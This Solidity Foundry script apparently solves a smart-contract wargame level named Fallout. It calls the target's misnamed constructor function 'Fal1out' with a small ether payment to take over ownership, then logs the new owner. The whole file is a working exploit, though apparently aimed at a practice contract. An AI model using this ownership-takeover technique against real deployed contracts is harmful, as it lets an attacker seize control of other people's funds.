// SPDX-License-Identifier: SEE LICENSE IN LICENSE
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import {Fallout} from "../src/Fallout.sol";
import "forge-std/console.sol";

contract FalloutScript is Script {
    Fallout public fallout = Fallout(payable(0xb8AE5bcfCe5Efc7794Ab68AAA0655B70F5Ce5Af9));

    function run() public {
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));

        // exploit: call misnamed constructor
        fallout.Fal1out{value: 0.001 ether}();

        console.log("new owner of the contract:", fallout.owner());
        console.log("my Address: ", vm.envAddress("MY_ADDRESS"));

        vm.stopBroadcast();
    }
}